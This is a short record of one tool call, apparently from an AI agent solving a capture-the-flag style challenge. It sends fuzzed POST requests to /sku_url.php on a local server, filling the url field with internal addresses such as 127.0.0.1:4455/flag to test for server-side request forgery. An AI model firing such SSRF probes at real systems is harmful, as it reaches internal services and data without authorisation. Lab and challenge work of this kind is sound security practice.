# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"packet":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}","variables":{"u":["http%3A%2F%2F127.0.0.1%3A4455%2Fflag","http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fsku%3DTRF123","http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fid%3D1","http%3A%2F%2F127.0.0.1%3A4455%2Findex.php"]}},"identifier":"ssrf_4455_more_paths"}
```

